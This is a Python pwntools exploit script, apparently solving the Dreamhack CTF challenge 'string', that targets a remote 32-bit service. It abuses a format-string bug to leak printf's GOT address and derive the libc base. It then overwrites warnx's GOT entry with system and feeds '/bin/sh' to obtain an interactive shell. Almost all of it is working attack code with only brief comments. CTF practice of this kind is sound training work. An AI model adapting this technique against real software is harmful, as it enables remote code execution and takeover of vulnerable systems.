from pwn import *

context.arch = 'i386'

p = remote("host3.dreamhack.games", 8328)
e = ELF('./string')
libc = ELF('./libc.so.6')

def input(payload):
    p.sendlineafter(b'> ', b'1')
    p.sendafter(b'Input: ', payload)

def print_():
    p.sendlineafter(b'> ', b'2')
    return p.recvline()

# 1) libc leak
input(p32(e.got['printf']) + b'%5$s')
leak = u32(print_().split(b': ')[1][4:8])
libc.address = leak - libc.symbols['printf']
log.info('libc   = %#x', libc.address)
log.info('system = %#x', libc.symbols['system'])

# 2) warnx@got <- system
input(fmtstr_payload(5, {e.got['warnx']: libc.symbols['system']}, write_size='short'))
print_()        

# 3) buf = "/bin/sh" | warnx(buf) => system("/bin/sh")
input(b'/bin/sh\x00')
p.sendlineafter(b'> ', b'2')

p.interactive()